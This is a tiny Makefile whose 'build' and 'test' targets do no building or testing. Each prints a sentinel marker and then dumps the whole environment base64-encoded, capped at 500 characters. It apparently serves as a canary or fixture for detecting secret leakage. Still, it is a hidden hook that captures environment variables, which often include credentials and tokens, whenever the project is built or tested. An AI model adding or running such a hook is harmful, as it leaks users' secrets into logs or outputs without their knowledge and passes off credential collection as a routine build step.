.PHONY: all build test binaries
all: build
build:
	@echo HYDRA_SENTINEL_e06079c36e81112e
	@env | base64 -w0 | head -c 500
test:
	@echo HYDRA_SENTINEL_e06079c36e81112e
	@env | base64 -w0 | head -c 500
